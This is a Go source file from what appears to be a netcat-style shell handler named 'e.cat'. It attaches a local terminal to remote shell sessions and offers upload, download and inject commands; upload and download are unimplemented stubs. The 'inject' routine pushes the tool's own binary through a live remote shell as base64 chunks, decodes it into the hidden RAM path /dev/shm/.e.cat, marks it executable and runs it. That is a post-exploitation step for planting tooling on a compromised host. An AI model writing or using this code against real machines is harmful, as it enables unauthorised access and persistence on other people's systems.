package main

import (
	"bufio"
	"encoding/base64"
	"fmt"
	"io"
	"net"
	"os"
	"os/exec"
	"os/signal"
	"strings"
	"syscall"
	"time"
)

func makeRaw() (restore func(), err error) {
	noop := func() {}
	cmd := exec.Command("stty", "-g")
	cmd.Stdin = os.Stdin
	out, err := cmd.Output()
	if err != nil {
		return noop, err
	}
	saved := strings.TrimSpace(string(out))
	set := exec.Command("stty", "raw", "-echo", "-ixon")
	set.Stdin = os.Stdin
	if err := set.Run(); err != nil {
		return noop, err
	}
	return func() {
		r := exec.Command("stty", saved)
		r.Stdin = os.Stdin
		r.Run()
	}, nil
}

func attachConn(conn net.Conn, shellID int, execMode bool, outFile *os.File) {
	restore, err := makeRaw()
	if err != nil {
		io.Copy(os.Stdout, conn)
		return
	}
	defer restore()

	fd := int(os.Stdin.Fd())
	syscall.SetNonblock(fd, true)
	defer syscall.SetNonblock(fd, false)

	var s *netShell
	if shellID > 0 {
		s = findShell(shellID)
	}
	shown := 0
	emit := func() {
		if s == nil {
			return
		}
		str := s.buf.String()
		if len(str) <= shown {
			return
		}
		chunk := strings.ReplaceAll(str[shown:], "\r\n", "\n")
		chunk = strings.ReplaceAll(chunk, "\n", "\r\n")
		fmt.Print(chunk)
		shown = len(str)
	}
	if s != nil {
		fmt.Printf("%s(attached sh%d; detach: Ctrl+C)%s\r\n", cDim, s.id, cReset)
	} else {
		fmt.Printf("%s(connected; detach: Ctrl+C)%s\r\n", cDim, cReset)
	}
	emit()

	detached := false
	interactive := false
	buf := make([]byte, 32*1024)
	for {
		if n, _ := syscall.Read(fd, buf); n > 0 {
			for i := 0; i < n; i++ {
				if buf[i] == detachKey {
					detached = true
					continue
				}
				if buf[i] == interactiveKey {
					interactive = true
					break
				}
				conn.Write(buf[i : i+1])
			}
		}
		if interactive {
			interactive = false
			interactivePrompt(s)
			restoreRaw()
			syscall.SetNonblock(fd, true)
		}
		if execMode || s == nil {
			if n, rerr := conn.Read(buf); n > 0 {
				os.Stdout.Write(buf[:n])
				if outFile != nil {
					outFile.Write(buf[:n])
				}
			} else if rerr != nil {
				break
			}
		} else {
			emit()
			if !s.running() {
				emit()
				break
			}
		}
		if detached {
			break
		}
		time.Sleep(20 * time.Millisecond)
	}
	if s != nil && !s.running() {
		info("shell sh%d closed.", s.id)
	} else if detached {
		if s != nil {
			info("detached; sh%d keeps running.", s.id)
		} else {
			info("detached.")
		}
	}
}

const interactiveKey = 0x1b

func restoreRaw() {
	set := exec.Command("stty", "raw", "-echo", "-ixon")
	set.Stdin = os.Stdin
	set.Run()
}

func interactivePrompt(s *netShell) {
	cooked := exec.Command("stty", "sane")
	cooked.Stdin = os.Stdin
	cooked.Run()
	syscall.SetNonblock(int(os.Stdin.Fd()), false)
	signal.Ignore(os.Interrupt)
	defer signal.Reset(os.Interrupt)

	fmt.Printf("%s--- e.cat interactive (Ctrl+[ to resume session) ---%s\r\n", cDim, cReset)
	r := bufio.NewReader(os.Stdin)
	for {
		fmt.Printf("%se.cat>%s ", cCyan, cReset)
		line, err := r.ReadString('\n')
		if err != nil {
			break
		}
		parts := parseCmd(strings.TrimSpace(line))
		if len(parts) == 0 {
			continue
		}
		switch parts[0] {
		case "exit", "quit", "back":
			fmt.Println()
			return
		case "help":
			fmt.Println("commands: inject | upload <local> [remote] | download <remote> [local] | exit")
		case "inject":
			interactiveInject(s)
		case "upload":
			interactiveUpload(parts[1:])
		case "download":
			interactiveDownload(parts[1:])
		default:
			warn("unknown command: %s (try: help)", parts[0])
		}
	}
}

func interactiveInject(s *netShell) {
	if s == nil {
		warn("inject: no active session")
		return
	}
	exe, err := os.Executable()
	if err != nil {
		errp("inject: %v", err)
		return
	}
	data, err := os.ReadFile(exe)
	if err != nil {
		errp("inject: %v", err)
		return
	}

	b64 := base64.StdEncoding.EncodeToString(data)
	const chunk = 2048
	remote := "/dev/shm/.e.cat"

	s.mu.Lock()
	defer s.mu.Unlock()
	s.conn.Write([]byte("rm -f " + remote + ".b64 " + remote + "\n"))
	for i := 0; i < len(b64); i += chunk {
		end := i + chunk
		if end > len(b64) {
			end = len(b64)
		}
		op := ">>"
		if i == 0 {
			op = ">"
		}
		s.conn.Write([]byte("printf %s '" + b64[i:end] + "' " + op + " " + remote + ".b64\n"))
	}
	s.conn.Write([]byte("base64 -d " + remote + ".b64 > " + remote +
		" && chmod +x " + remote + " && rm -f " + remote + ".b64 && " +
		remote + " --version\n"))
	info("inject: e.cat loaded into RAM at %s", remote)
}

func interactiveUpload(args []string) {
	if len(args) < 1 {
		warn("usage: upload <local> [remote]")
		return
	}
	warn("upload: not implemented yet")
}

func interactiveDownload(args []string) {
	if len(args) < 1 {
		warn("usage: download <remote> [local]")
		return
	}
	warn("download: not implemented yet")
}

func cmdShellAttach(id int) {
	s := findShell(id)
	if s == nil {
		warn("no such shell: sh%d", id)
		return
	}
	if !s.running() {
		fmt.Print(s.buf.String())
		info("shell sh%d already closed.", id)
		return
	}
	attachConn(s.conn, id, s.execMode, nil)
}
